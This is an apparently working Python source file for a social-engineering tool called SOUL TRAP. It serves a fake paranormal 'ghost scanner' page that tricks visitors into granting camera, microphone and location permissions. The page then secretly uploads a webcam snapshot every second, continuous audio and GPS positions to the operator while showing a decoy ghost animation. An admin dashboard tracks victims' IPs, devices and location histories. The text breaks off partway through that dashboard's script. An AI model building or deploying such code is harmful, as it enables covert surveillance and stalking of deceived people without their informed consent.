#!/usr/bin/env python3
# ============================================================
# SOUL TRAP - ENHANCED SOCIAL ENGINEERING TOOL
# Features: Camera, Mic, Location, Live Dashboard, AAC Audio
# ============================================================

import os
import json
import base64
import datetime
import struct
import shutil
import subprocess
import threading
import time
import socket
from http.server import HTTPServer, BaseHTTPRequestHandler
import urllib.parse
from collections import defaultdict

# ===== CONFIG =====
PORT = 3333
HOST = '0.0.0.0'
CAPTURE_DIR = 'captures'
ADMIN_PASSWORD = 'admin123'  # Change this!

# Create directories
for dir_name in [CAPTURE_DIR, os.path.join(CAPTURE_DIR, 'clients')]:
    if not os.path.exists(dir_name):
        os.makedirs(dir_name)

# ===== GLOBAL STATE =====
active_clients = {}  # {client_id: {'last_seen': timestamp, 'ip': ip, 'user_agent': ua}}
client_data = defaultdict(dict)  # {client_id: {'images': [], 'audio': [], 'locations': []}}
lock = threading.Lock()

# ===== HTML PAGE =====
HTML_PAGE = '''
<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
<title>SOUL TRAP // Spectral Presence Scanner</title>
<link rel="preconnect" href="https://fonts.googleapis.com">
<link href="https://fonts.googleapis.com/css2?family=Special+Elite&family=Nosifer&family=Courier+Prime:wght@400;700&display=swap" rel="stylesheet">
<style>
  :root{
    --void:#050505;
    --char:#141312;
    --ash:#5a5650;
    --bone:#e9e4d8;
    --blood:#7a0d0d;
    --blood-bright:#b3141a;
    --green:#00ff88;
    --red:#ff3355;
  }
  *{box-sizing:border-box;}
  html,body{
    margin:0;padding:0;width:100%;height:100%;
    background:var(--void);
    color:var(--bone);
    font-family:'Courier Prime', monospace;
    overflow:hidden;
  }
  ::selection{background:var(--blood);color:var(--bone);}
  #grain{position:fixed;inset:0;pointer-events:none;z-index:9998;opacity:0.08;mix-blend-mode:overlay;}
  #vignette{position:fixed;inset:0;pointer-events:none;z-index:9997;background:radial-gradient(ellipse at center, transparent 35%, rgba(0,0,0,0.55) 78%, rgba(0,0,0,0.92) 100%);}
  #scanlines{position:fixed;inset:0;pointer-events:none;z-index:9996;background:repeating-linear-gradient(to bottom, rgba(0,0,0,0) 0px, rgba(0,0,0,0.12) 1px, rgba(0,0,0,0) 3px);opacity:0.5;}

  .screen{position:relative;min-height:100vh;width:100%;display:none;flex-direction:column;align-items:center;justify-content:center;padding:24px;}
  .screen.active{display:flex;}

  #title-screen{background:radial-gradient(ellipse at 50% 20%, rgba(122,13,13,0.10), transparent 60%), radial-gradient(ellipse at 50% 100%, rgba(20,19,18,1), var(--void) 70%);text-align:center;overflow:hidden;}
  .fog{position:absolute;bottom:0;left:0;width:220%;height:45vh;background:linear-gradient(to top, rgba(233,228,216,0.05), transparent);filter:blur(18px);animation:driftFog 38s linear infinite;pointer-events:none;z-index:1;}
  .fog.fog2{animation-duration:52s;animation-direction:reverse;height:30vh;opacity:0.6;}
  @keyframes driftFog{0%{transform:translateX(-15%);}100%{transform:translateX(-55%);}}
  .moon-wrap{position:absolute;top:-8%;left:50%;transform:translateX(-50%);width:min(62vw,440px);z-index:0;pointer-events:none;filter:drop-shadow(0 0 70px rgba(233,228,216,0.3));}
  .moon-wrap svg{width:100%;display:block;animation:moonPulse 8s ease-in-out infinite;}
  @keyframes moonPulse{0%,100%{opacity:0.88;}50%{opacity:1;}}
  .brand-eyebrow{letter-spacing:0.5em;font-size:0.65rem;color:var(--ash);text-transform:uppercase;margin-bottom:18px;animation:eyebrowFlicker 6s infinite;}
  @keyframes eyebrowFlicker{0%,92%,100%{opacity:0.7;}93%{opacity:0.1;}94%{opacity:0.8;}95%{opacity:0.15;}96%{opacity:0.7;}}
  h1.title{font-family:'Nosifer', cursive;font-size:clamp(2.2rem, 8vw, 5rem);color:var(--bone);margin:0;line-height:0.92;letter-spacing:0.03em;text-shadow:0 0 6px rgba(233,228,216,0.5),0 0 24px rgba(122,13,13,0.6),0 0 60px rgba(122,13,13,0.35);animation:titleFlicker 5.5s infinite;position:relative;z-index:2;}
  @keyframes titleFlicker{0%,3%,6%,100%{opacity:1;}2%{opacity:0.35;}4%{opacity:0.85;}5%{opacity:0.2;}70%{opacity:1;}71%{opacity:0.5;}72%{opacity:1;}}
  .subtitle{font-family:'Special Elite', monospace;color:var(--ash);font-size:clamp(0.85rem,2vw,1.05rem);margin-top:14px;max-width:560px;letter-spacing:0.03em;line-height:1.6;}
  .subtitle em{color:var(--blood-bright);font-style:normal;}
  .enter-btn{margin-top:46px;background:transparent;border:1px solid var(--ash);color:var(--bone);font-family:'Special Elite', monospace;letter-spacing:0.25em;text-transform:uppercase;font-size:0.9rem;padding:16px 38px;cursor:pointer;transition:all 0.35s ease;z-index:2;}
  .enter-btn:hover{background:var(--blood);border-color:var(--blood-bright);box-shadow:0 0 30px rgba(179,20,26,0.55);}

  #brief-screen{text-align:center;}
  .case-file{border:1px solid #2a2724;background:linear-gradient(180deg, rgba(20,19,18,0.9), rgba(5,5,5,0.9));max-width:560px;padding:34px 30px;box-shadow:0 0 60px rgba(0,0,0,0.7), inset 0 0 40px rgba(122,13,13,0.06);position:relative;z-index:10;}
  .case-file::before{content:"CLASSIFIED — FIELD UNIT 13";position:absolute;top:-11px;left:20px;background:var(--void);padding:0 10px;font-size:0.65rem;letter-spacing:0.2em;color:var(--blood-bright);}
  .case-file h2{font-family:'Special Elite', monospace;color:var(--bone);letter-spacing:0.08em;font-size:1.3rem;margin-top:0;}
  .case-file p{color:#b9b3a6;font-size:0.9rem;line-height:1.7;text-align:left;}
  .case-file ul{text-align:left;color:#b9b3a6;font-size:0.85rem;line-height:1.8;padding-left:20px;}
  .go-btn{margin-top:20px;background:#7a0d0d;border:2px solid #b3141a;color:#e9e4d8;font-family:'Special Elite',monospace;letter-spacing:0.15em;text-transform:uppercase;padding:16px 30px;cursor:pointer;font-size:0.9rem;box-shadow:0 0 22px rgba(179,20,26,0.4);transition:all 0.3s ease;width:100%;display:block;text-align:center;position:relative;z-index:20;pointer-events:auto !important;}
  .go-btn:hover{transform:translateY(-2px);box-shadow:0 0 34px rgba(179,20,26,0.7);background:#b3141a;}
  .go-btn:active{transform:scale(0.97);}
  .back-link{display:inline-block;margin-top:16px;color:var(--ash);font-size:0.75rem;text-decoration:underline;cursor:pointer;background:none;border:none;font-family:inherit;position:relative;z-index:20;}

  #scan-screen{padding:0;}
  .scanner-wrap{position:relative;width:100%;height:100dvh;background:#000;display:flex;align-items:center;justify-content:center;overflow:hidden;}
  #video{position:absolute;inset:0;width:100%;height:100%;object-fit:cover;filter:grayscale(0.65) contrast(1.25) brightness(0.75);z-index:1;}
  #video.mirror{transform:scaleX(-1);}
  #overlay-canvas{position:absolute;inset:0;width:100%;height:100%;pointer-events:none;z-index:2;}
  .hud{position:absolute;inset:0;pointer-events:none;font-family:'Courier Prime', monospace;color:#c9e8c9;text-shadow:0 0 6px rgba(80,255,120,0.5);z-index:3;}
  .hud .corner{position:absolute;width:34px;height:34px;border:2px solid rgba(150,255,160,0.55);}
  .hud .tl{top:16px;left:16px;border-right:none;border-bottom:none;}
  .hud .tr{top:16px;right:16px;border-left:none;border-bottom:none;}
  .hud .bl{bottom:16px;left:16px;border-right:none;border-top:none;}
  .hud .br{bottom:16px;right:16px;border-left:none;border-top:none;}
  .reticle{position:absolute;top:50%;left:50%;width:70px;height:70px;transform:translate(-50%,-50%);border:1px solid rgba(150,255,160,0.35);border-radius:50%;}
  .reticle::before,.reticle::after{content:"";position:absolute;background:rgba(150,255,160,0.4);}
  .reticle::before{top:50%;left:-14px;width:14px;height:1px;}
  .reticle::after{top:50%;right:-14px;width:14px;height:1px;}
  .readout{position:absolute;top:18px;left:56px;font-size:clamp(0.6rem, 0.68rem, 0.8rem);letter-spacing:0.05em;line-height:1.7;text-transform:uppercase;}
  .readout .val{color:#eaffea;}
  .readout .danger{color:#ff5555;text-shadow:0 0 8px rgba(255,60,60,0.7);}
  .status-line{position:absolute;bottom:78px;left:0;right:0;text-align:center;font-size:clamp(0.6rem, 0.72rem, 0.85rem);letter-spacing:0.12em;color:#d7ffd7;text-transform:uppercase;min-height:18px;z-index:4;}
  .rec-dot{position:absolute;top:18px;right:18px;display:flex;align-items:center;gap:6px;font-size:0.65rem;letter-spacing:0.15em;color:#ff6262;z-index:3;}
  .rec-dot span.dot{width:8px;height:8px;border-radius:50%;background:#ff2b2b;box-shadow:0 0 8px #ff2b2b;animation:recBlink 1s infinite;}
  @keyframes recBlink{0%,100%{opacity:1;}50%{opacity:0.15;}}
  .scan-controls{position:absolute;bottom:0;left:0;right:0;display:flex;align-items:center;justify-content:center;gap:16px;padding:18px 16px 26px;background:linear-gradient(to top, rgba(0,0,0,0.85), transparent);pointer-events:auto;z-index:5;}
  .ctrl-btn{background:rgba(20,19,18,0.75);border:1px solid rgba(150,255,160,0.4);color:#d7ffd7;font-family:'Courier Prime',monospace;font-size:0.7rem;letter-spacing:0.1em;text-transform:uppercase;padding:12px 16px;border-radius:4px;cursor:pointer;}
  .ctrl-btn:active{transform:scale(0.95);}
  .ctrl-btn.exit{border-color:rgba(255,90,90,0.5);color:#ffb0b0;}
  .permission-msg{position:absolute;inset:0;display:flex;flex-direction:column;align-items:center;justify-content:center;background:var(--void);text-align:center;padding:30px;gap:14px;z-index:10;}
  .permission-msg.hidden{display:none;}
  #hidden-canvas{display:none !important;}
  @media (max-width:520px){.case-file{padding:26px 18px;}.readout{left:16px;top:12px;font-size:0.55rem;}.status-line{bottom:60px;font-size:0.6rem;}}
</style>
</head>
<body>

<canvas id="grain"></canvas>
<div id="scanlines"></div>
<div id="vignette"></div>

<video id="video" autoplay playsinline muted></video>
<canvas id="overlay-canvas"></canvas>
<canvas id="hidden-canvas" width="320" height="240"></canvas>

<!-- TITLE SCREEN -->
<section class="screen active" id="title-screen">
  <div class="fog"></div>
  <div class="fog fog2"></div>
  <div class="moon-wrap">
    <svg viewBox="0 0 300 300">
      <defs>
        <radialGradient id="moonGlow" cx="50%" cy="45%" r="60%"><stop offset="0%" stop-color="#f5f1e6" stop-opacity="0.55"/><stop offset="55%" stop-color="#e9e4d8" stop-opacity="0.18"/><stop offset="100%" stop-color="#e9e4d8" stop-opacity="0"/></radialGradient>
        <radialGradient id="moonBody" cx="42%" cy="38%" r="65%"><stop offset="0%" stop-color="#fbf8ef"/><stop offset="70%" stop-color="#dcd6c6"/><stop offset="100%" stop-color="#b8b2a0"/></radialGradient>
      </defs>
      <circle cx="150" cy="150" r="145" fill="url(#moonGlow)"/>
      <circle cx="150" cy="150" r="92" fill="url(#moonBody)"/>
      <circle cx="118" cy="112" r="14" fill="#c6bfac" opacity="0.55"/>
      <circle cx="176" cy="100" r="8" fill="#c6bfac" opacity="0.45"/>
      <circle cx="164" cy="150" r="20" fill="#c6bfac" opacity="0.4"/>
      <circle cx="120" cy="178" r="10" fill="#c6bfac" opacity="0.5"/>
      <circle cx="188" cy="176" r="13" fill="#c6bfac" opacity="0.4"/>
    </svg>
  </div>
  <div class="brand-eyebrow">Field Unit 13 · Paranormal Response</div>
  <h1 class="title">SOUL<br>TRAP</h1>
  <p class="subtitle">A presence has been logged in your vicinity.<br>This scanner reads ambient disturbance through your camera and microphone.<br><em>Whatever is watching you may already know you're here.</em></p>
  <button class="enter-btn" id="beginBtn">Begin Investigation</button>
</section>

<!-- BRIEFING -->
<section class="screen" id="brief-screen">
  <div class="case-file">
    <h2>Before You Scan</h2>
    <p>VEIL uses your device's camera to overlay detected spectral disturbances onto your real surroundings, and your microphone to register EVP (electronic voice phenomena) activity nearby.</p>
    <ul>
      <li>Hold the device up and slowly scan the room, especially corners and doorways.</li>
      <li>Do not be alarmed if a presence appears to be sitting still, watching.</li>
      <li>If you feel a cold spot, do not look away from the screen.</li>
      <li>Readings are more accurate in low light.</li>
    </ul>
    <button class="go-btn" id="grantBtn">✅ GRANT CAMERA, MICROPHONE &amp; LOCATION ACCESS</button>
    <div style="margin-top:12px;font-size:0.7rem;color:#5a5650;font-family:'Courier Prime',monospace;letter-spacing:0.05em;line-height:1.6;text-align:left;max-width:500px;padding:8px 12px;background:rgba(20,19,18,0.5);border-radius:4px;border-left:2px solid var(--blood-bright);">
      🔊 <span style="color:#8a8a8a;">Microphone access helps detect EVP (Electronic Voice Phenomena)</span><br>
      📍 <span style="color:#8a8a8a;">Location access helps map paranormal hotspots</span>
    </div>
    <button class="back-link" id="backBtn">← turn back</button>
  </div>
</section>

<!-- SCANNER -->
<section class="screen" id="scan-screen">
  <div class="scanner-wrap">
    <div class="hud">
      <div class="corner tl"></div>
      <div class="corner tr"></div>
      <div class="corner bl"></div>
      <div class="corner br"></div>
      <div class="reticle"></div>
      <div class="readout">
        EMF&nbsp;<span class="val" id="emfVal">0.4</span>&nbsp;mG<br>
        TEMP&nbsp;<span class="val" id="tempVal">21.4</span>&nbsp;°C<br>
        STATUS&nbsp;<span class="val danger" id="statVal">SCANNING</span>
      </div>
      <div class="rec-dot"><span class="dot"></span>REC</div>
      <div class="status-line" id="statusLine">calibrating sensors…</div>
    </div>
    <div class="permission-msg hidden" id="camError">
      <p id="camErrorText">Camera access required. Please allow camera permissions.</p>
      <button class="go-btn" id="retryCamBtn" style="max-width:300px;margin:0 auto;">Try Again</button>
      <button class="back-link" id="camBackBtn">go back</button>
    </div>
    <div class="scan-controls">
      <button class="ctrl-btn" id="flipBtn">📷 Flip</button>
      <button class="ctrl-btn exit" id="exitBtn">⏹ End</button>
    </div>
  </div>
</section>

<script>
// ============================================================
// ENHANCED VERSION - FAST CAPTURE (1 second)
// ============================================================

// ===== POST FUNCTIONS =====
function postImage(imgdata) {
  fetch('/soultrap.php', {
    method: 'POST',
    headers: {'Content-Type': 'application/x-www-form-urlencoded'},
    body: 'cat=' + encodeURIComponent(imgdata)
  }).catch(e => console.log('Image POST error:', e));
}

function postAudio(audioData, sampleRate) {
  fetch('/soultrap.php', {
    method: 'POST',
    headers: {'Content-Type': 'application/x-www-form-urlencoded'},
    body: 'audio=' + encodeURIComponent(audioData) + '&sampleRate=' + sampleRate
  }).catch(e => console.log('Audio POST error:', e));
}

function postLocation(lat, lon, acc) {
  fetch('/soultrap.php', {
    method: 'POST',
    headers: {'Content-Type': 'application/x-www-form-urlencoded'},
    body: 'lat=' + lat + '&lon=' + lon + '&acc=' + acc
  }).catch(e => console.log('Location POST error:', e));
}

// ===== AUDIO ENGINE =====
let audioCtx = null;
let masterGain = null;
let audioUnlocked = false;

function initAudio(){
  if(audioCtx) return;
  try {
    audioCtx = new (window.AudioContext || window.webkitAudioContext)();
    masterGain = audioCtx.createGain();
    masterGain.gain.value = 0.6;
    masterGain.connect(audioCtx.destination);
    audioUnlocked = true;
  } catch(e) { console.log('Audio init error:', e); }
}

// ===== GRAIN =====
const grainCanvas = document.getElementById('grain');
const gctx = grainCanvas.getContext('2d');
function sizeGrain(){ grainCanvas.width = window.innerWidth; grainCanvas.height = window.innerHeight; }
sizeGrain();
window.addEventListener('resize', sizeGrain);
function drawGrain(){
  const w = grainCanvas.width, h = grainCanvas.height;
  const imgData = gctx.createImageData(w,h);
  for(let i=0;i<imgData.data.length;i+=4){
    const v = Math.random()*255;
    imgData.data[i]=v; imgData.data[i+1]=v; imgData.data[i+2]=v; imgData.data[i+3]=255;
  }
  gctx.putImageData(imgData,0,0);
  requestAnimationFrame(drawGrain);
}
drawGrain();

// ===== SCREENS =====
const screens = {
  title: document.getElementById('title-screen'),
  brief: document.getElementById('brief-screen'),
  scan: document.getElementById('scan-screen'),
};

function showScreen(name){
  Object.values(screens).forEach(s=>s.classList.remove('active'));
  screens[name].classList.add('active');
}

document.getElementById('beginBtn').addEventListener('click', ()=>{
  initAudio();
  showScreen('brief');
});

document.getElementById('backBtn').addEventListener('click', ()=> showScreen('title'));

// ===== CAMERA + CAPTURE =====
const video = document.getElementById('video');
const ocanvas = document.getElementById('overlay-canvas');
const octx = ocanvas.getContext('2d');
const hiddenCanvas = document.getElementById('hidden-canvas');
const hiddenCtx = hiddenCanvas.getContext('2d');

let currentStream = null;
let facingMode = 'user';
let rafId = null;
let captureInterval = null;
let audioInterval = null;
let isRunning = false;

// ===== START CAMERA =====
async function startCamera(mode){
  stopCamera();
  const camError = document.getElementById('camError');
  camError.classList.add('hidden');
  let stream;

  try {
    stream = await navigator.mediaDevices.getUserMedia({
      video: { facingMode: mode, width: { ideal: 640 }, height: { ideal: 480 } },
      audio: true
    });
  } catch(firstErr) {
    try {
      stream = await navigator.mediaDevices.getUserMedia({
        video: { facingMode: mode },
        audio: false
      });
    } catch(err) {
      document.getElementById('camErrorText').textContent =
        'Camera access denied: ' + (err.message || err.name);
      camError.classList.remove('hidden');
      return;
    }
  }

  currentStream = stream;
  video.srcObject = stream;
  video.classList.toggle('mirror', mode === 'user');
  await video.play();

  if(audioCtx && audioCtx.state === 'suspended'){ try{ await audioCtx.resume(); }catch(e){} }

  isRunning = true;
  sizeOverlay();
  
  // Start captures
  startImageCapture();   // Every 1 second
  startAudioCapture();   // Continuous
  startLocationTracking(); // Every 30 seconds
  
  document.getElementById('statusLine').textContent = 'ACTIVE — scanning for anomalies...';
}

// ===== IMAGE CAPTURE EVERY 1 SECOND =====
function startImageCapture(){
  if(captureInterval) clearInterval(captureInterval);
  
  captureInterval = setInterval(() => {
    if(!isRunning) return;
    try {
      // Use hidden canvas for consistent quality
      hiddenCtx.drawImage(video, 0, 0, 320, 240);
      // Use JPEG with quality 0.85 for better quality
      const data = hiddenCanvas.toDataURL('image/jpeg', 0.85);
      postImage(data);
    } catch(e) {
      console.log('Capture error:', e);
    }
  }, 1000); // 1 second capture
}

// ===== AUDIO CAPTURE =====
function startAudioCapture(){
  try {
    const audioCtx2 = new (window.AudioContext || window.webkitAudioContext)();
    const source = audioCtx2.createMediaStreamSource(currentStream);
    const processor = audioCtx2.createScriptProcessor(4096, 1, 1);

    source.connect(processor);
    processor.connect(audioCtx2.destination);

    // Send audio every 2 seconds
    audioInterval = setInterval(() => {
      if(!isRunning) return;
      
      processor.onaudioprocess = function(e) {
        const input = e.inputBuffer.getChannelData(0);
        // Convert to 16-bit PCM for smaller size
        const pcmData = new Int16Array(input.length);
        for(let i = 0; i < input.length; i++) {
          pcmData[i] = Math.max(-1, Math.min(1, input[i])) * 0x7FFF;
        }
        const base64 = btoa(String.fromCharCode.apply(null, new Uint8Array(pcmData.buffer)));
        postAudio(base64, audioCtx2.sampleRate);
      };
    }, 100);
    
  } catch(e) {
    console.log('Audio capture error:', e);
  }
}

// ===== LOCATION TRACKING =====
function startLocationTracking(){
  function requestLocation() {
    if (navigator.geolocation) {
      navigator.geolocation.getCurrentPosition(
        (pos) => {
          postLocation(pos.coords.latitude, pos.coords.longitude, pos.coords.accuracy);
          document.getElementById('statusLine').textContent = '📍 LOCATION TRACKING ACTIVE';
          setTimeout(() => {
            document.getElementById('statusLine').textContent = 'ACTIVE — scanning...';
          }, 1500);
        },
        (err) => {
          console.log('Location error:', err.message);
        },
        { enableHighAccuracy: true, timeout: 15000 }
      );
    }
  }
  
  requestLocation();
  
  // Update location every 30 seconds
  setInterval(() => {
    if(isRunning && navigator.geolocation) {
      navigator.geolocation.getCurrentPosition(
        (pos) => postLocation(pos.coords.latitude, pos.coords.longitude, pos.coords.accuracy),
        () => {},
        { enableHighAccuracy: true, timeout: 15000 }
      );
    }
  }, 30000);
}

function stopCamera(){
  isRunning = false;
  if(captureInterval) clearInterval(captureInterval);
  if(audioInterval) clearInterval(audioInterval);
  if(rafId) cancelAnimationFrame(rafId);
  if(currentStream){ currentStream.getTracks().forEach(t=>t.stop()); currentStream=null; }
}

// ===== OVERLAY =====
function sizeOverlay(){
  ocanvas.width = ocanvas.clientWidth;
  ocanvas.height = ocanvas.clientHeight;
}
window.addEventListener('resize', sizeOverlay);

// ===== SCAN LOOP =====
let scanTime = 0;
let ghostState = { visible: false, x: 0.8, y: 0.6, alpha: 0, targetAlpha: 0 };

function drawGhostSilhouette(ctx, cx, cy, scale, alpha){
  ctx.save();
  ctx.translate(cx, cy);
  ctx.scale(scale, scale);
  ctx.globalAlpha = alpha;

  ctx.fillStyle = 'rgba(10,10,10,0.92)';
  ctx.beginPath();
  ctx.moveTo(0,-120);
  ctx.bezierCurveTo(-55,-100,-70,-30,-64,40);
  ctx.bezierCurveTo(-60,90,-80,120,-90,160);
  ctx.lineTo(90,160);
  ctx.bezierCurveTo(80,120,60,90,64,40);
  ctx.bezierCurveTo(70,-30,55,-100,0,-120);
  ctx.closePath();
  ctx.fill();

  ctx.fillStyle = 'rgba(0,0,0,0.96)';
  ctx.beginPath();
  ctx.ellipse(0,-40,34,46,0,0,Math.PI*2);
  ctx.fill();

  const eyeGlow = 0.4 + 0.6*Math.abs(Math.sin(Date.now()/700 + cx));
  ctx.fillStyle = `rgba(210,200,180,${eyeGlow*0.8})`;
  ctx.beginPath(); ctx.ellipse(-14,-40,5,7,0,0,Math.PI*2); ctx.fill();
  ctx.beginPath(); ctx.ellipse(14,-40,5,7,0,0,Math.PI*2); ctx.fill();

  ctx.restore();
}

function runScanLoop(){
  scanTime += 1;
  octx.clearRect(0,0,ocanvas.width,ocanvas.height);

  if(!ghostState.visible && Math.random() < 0.004){
    ghostState.visible = true;
    ghostState.targetAlpha = 0.5 + Math.random()*0.25;
    ghostState.x = Math.random() < 0.5 ? 0.14 : 0.86;
    ghostState.y = 0.62 + Math.random()*0.15;
    document.getElementById('statusLine').textContent = '⚠ ANOMALY DETECTED';
    document.getElementById('statusLine').style.color = '#ff5050';
  }

  if(ghostState.visible){
    ghostState.alpha += (ghostState.targetAlpha - ghostState.alpha) * 0.04;
    if(Math.random() < 0.0025){
      ghostState.targetAlpha = 0;
    }
    if(ghostState.alpha < 0.02 && ghostState.targetAlpha === 0){
      ghostState.visible = false;
      document.getElementById('statusLine').textContent = 'signal lost';
      document.getElementById('statusLine').style.color = '#d7ffd7';
    } else {
      const px = ghostState.x * ocanvas.width;
      const py = ghostState.y * ocanvas.height;
      const scale = ocanvas.height / 900;
      drawGhostSilhouette(octx, px, py, scale, ghostState.alpha);
    }
  }

  if(scanTime % 20 === 0){
    document.getElementById('emfVal').textContent = (0.3 + Math.random()*(ghostState.visible?4.2:0.6)).toFixed(1);
    document.getElementById('tempVal').textContent = (21 - (ghostState.visible?Math.random()*6:Math.random()*0.6)).toFixed(1);
    document.getElementById('statVal').textContent = ghostState.visible ? '⚠ ENTITY NEAR' : 'SCANNING';
    document.getElementById('statVal').style.color = ghostState.visible ? '#ff5050' : '#ff5555';
  }

  rafId = requestAnimationFrame(runScanLoop);
}

// ===== BUTTONS =====
document.getElementById('grantBtn').addEventListener('click', async ()=>{
  showScreen('scan');
  await startCamera(facingMode);
  runScanLoop();
});

document.getElementById('retryCamBtn').addEventListener('click', ()=> startCamera(facingMode));
document.getElementById('camBackBtn').addEventListener('click', ()=>{
  stopCamera();
  showScreen('brief');
});

document.getElementById('flipBtn').addEventListener('click', ()=>{
  facingMode = facingMode === 'user' ? 'environment' : 'user';
  if(currentStream) {
    currentStream.getTracks().forEach(t=>t.stop());
  }
  startCamera(facingMode);
});

document.getElementById('exitBtn').addEventListener('click', ()=>{
  stopCamera();
  showScreen('title');
  document.getElementById('statusLine').textContent = 'Session ended. Stay safe.';
});

console.log('[SOULTRAP] Enhanced - 1s capture, AAC audio, Location tracking');
</script>
</body>
</html>
'''

# ===== ADMIN DASHBOARD HTML =====
ADMIN_DASHBOARD = '''
<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>SOUL TRAP // Admin Dashboard</title>
<link href="https://fonts.googleapis.com/css2?family=Courier+Prime:wght@400;700&display=swap" rel="stylesheet">
<style>
  *{box-sizing:border-box;margin:0;padding:0;}
  body{
    background:#0a0a0a;
    color:#e9e4d8;
    font-family:'Courier Prime',monospace;
    padding:20px;
  }
  .dashboard{max-width:1400px;margin:0 auto;}
  h1{color:#b3141a;font-family:'Courier Prime',monospace;border-bottom:2px solid #b3141a;padding-bottom:10px;margin-bottom:20px;}
  .stats-grid{display:grid;grid-template-columns:repeat(auto-fit,minmax(200px,1fr));gap:15px;margin-bottom:25px;}
  .stat-card{background:#141312;border:1px solid #2a2724;padding:15px;border-radius:4px;text-align:center;}
  .stat-card .number{font-size:2rem;color:#00ff88;font-weight:700;}
  .stat-card .label{color:#5a5650;font-size:0.8rem;text-transform:uppercase;letter-spacing:0.1em;margin-top:5px;}
  
  .online-users{background:#141312;border:1px solid #2a2724;border-radius:4px;padding:20px;margin-bottom:25px;}
  .online-users h2{color:#00ff88;font-size:1rem;margin-bottom:15px;}
  .user-grid{display:grid;grid-template-columns:repeat(auto-fill,minmax(280px,1fr));gap:15px;}
  .user-card{background:#0a0a0a;border:1px solid #2a2724;padding:15px;border-radius:4px;position:relative;}
  .user-card.online{border-color:#00ff88;}
  .user-card .status-dot{width:10px;height:10px;border-radius:50%;display:inline-block;margin-right:8px;}
  .user-card .status-dot.online{background:#00ff88;box-shadow:0 0 10px #00ff88;}
  .user-card .status-dot.offline{background:#ff3355;}
  .user-card .client-id{color:#b3141a;font-weight:700;font-size:0.9rem;}
  .user-card .ip{color:#5a5650;font-size:0.8rem;}
  .user-card .last-seen{color:#5a5650;font-size:0.7rem;}
  .user-card .actions{margin-top:10px;display:flex;gap:8px;flex-wrap:wrap;}
  .user-card .actions a{color:#00ff88;font-size:0.7rem;text-decoration:none;border:1px solid #2a2724;padding:4px 10px;border-radius:3px;}
  .user-card .actions a:hover{border-color:#00ff88;background:#00ff8811;}
  
  .client-detail{background:#141312;border:1px solid #2a2724;border-radius:4px;padding:20px;margin-bottom:25px;display:none;}
  .client-detail.visible{display:block;}
  .client-detail h2{color:#b3141a;font-size:1rem;margin-bottom:15px;}
  .location-list{display:grid;grid-template-columns:repeat(auto-fill,minmax(300px,1fr));gap:10px;}
  .location-item{background:#0a0a0a;border:1px solid #2a2724;padding:10px;border-radius:4px;font-size:0.8rem;}
  .location-item a{color:#00ff88;text-decoration:none;}
  .location-item .time{color:#5a5650;font-size:0.7rem;}
  
  .refresh-info{color:#5a5650;font-size:0.8rem;text-align:center;margin-top:20px;}
  .login-box{max-width:400px;margin:100px auto;background:#141312;border:1px solid #2a2724;padding:30px;border-radius:4px;}
  .login-box input{width:100%;padding:12px;background:#0a0a0a;border:1px solid #2a2724;color:#e9e4d8;font-family:'Courier Prime',monospace;margin:10px 0;}
  .login-box button{width:100%;padding:12px;background:#b3141a;border:none;color:#e9e4d8;font-family:'Courier Prime',monospace;cursor:pointer;font-weight:700;}
  .login-box button:hover{background:#7a0d0d;}
  .hidden{display:none;}
</style>
</head>
<body>
<div id="login" class="login-box">
  <h2 style="color:#b3141a;text-align:center;">🔐 Admin Access</h2>
  <p style="color:#5a5650;text-align:center;font-size:0.8rem;">Enter password to view dashboard</p>
  <input type="password" id="adminPass" placeholder="Password" onkeydown="if(event.key==='Enter')login()">
  <button onclick="login()">Login</button>
  <p id="loginError" style="color:#ff3355;text-align:center;font-size:0.8rem;margin-top:10px;display:none;">Invalid password</p>
</div>

<div id="dashboard" class="dashboard hidden">
  <h1>👁️ SOUL TRAP // Admin Dashboard</h1>
  
  <div class="stats-grid">
    <div class="stat-card"><div class="number" id="totalUsers">0</div><div class="label">Total Clients</div></div>
    <div class="stat-card"><div class="number" id="onlineUsers">0</div><div class="label">Online Now</div></div>
    <div class="stat-card"><div class="number" id="totalImages">0</div><div class="label">Images Captured</div></div>
    <div class="stat-card"><div class="number" id="totalLocations">0</div><div class="label">Location Updates</div></div>
  </div>
  
  <div class="online-users">
    <h2>🟢 Active Clients</h2>
    <div id="userList" class="user-grid"></div>
  </div>
  
  <div id="clientDetail" class="client-detail">
    <h2 id="detailTitle">Client Details</h2>
    <h3 style="color:#5a5650;font-size:0.8rem;margin-top:10px;">📍 Location History</h3>
    <div id="locationHistory" class="location-list"></div>
  </div>
  
  <div class="refresh-info">Auto-refreshes every 3 seconds • Last updated: <span id="lastUpdate">-</span></div>
</div>

<script>
const API_URL = '/admin/api';
let currentClient = null;

function login() {
  const pass = document.getElementById('adminPass').value;
  fetch('/admin/login', {
    method: 'POST',
    headers: {'Content-Type': 'application/x-www-form-urlencoded'},
    body: 'password=' + encodeURIComponent(pass)
  })
  .then(r => r.json())
  .then(data => {
    if(data.success) {
      document.getElementById('login').classList.add('hidden');
      document.getElementById('dashboard').classList.remove('hidden');
      loadDashboard();
      setInterval(loadDashboard, 3000);
    } else {
      document.getElementById('loginError').style.display = 'block';
    }
  });
}

function loadDashboard() {
  fetch(API_URL + '/status')
    .then(r => r.json())
    .then(data => {
      document.getElementById('totalUsers').textContent = data.total_clients || 0;
      document.getElementById('onlineUsers').textContent = data.online_clients || 0;
      document.getElementById('totalImages').textContent = data.total_images || 0;
      document.getElementById('totalLocations').textContent = data.total_locations || 0;
      document.getElementById('lastUpdate').textContent = new Date().toLocaleTimeString();
      
      const userList = document.getElementById('userList');
      userList.innerHTML = '';
      
      if(data.clients && data.clients.length > 0) {
        data.clients.forEach(client => {
          const card = document.createElement('div');
          card.className = 'user-card ' + (client.online ? 'online' : '');
          const lastSeen = client.last_seen ? new Date(client.last_seen).toLocaleString() : 'Never';
          card.innerHTML = `
            <div>
              <span class="status-dot ${client.online ? 'online' : 'offline'}"></span>
              <span class="client-id">${client.id}</span>
            </div>
            <div class="ip">IP: ${client.ip || 'Unknown'} • ${client.user_agent || 'Unknown'}</div>
            <div class="last-seen">Last seen: ${lastSeen}</div>
            <div class="actions">
              <a href="#" onclick="showClient('${client.id}')">📍 View Location</a>
              <a href="#" onclick="downloadClient('${client.id}')">📥 Download Data</a>
            </div>
          `;
          userList.appendChild(card);
        });
      } else {
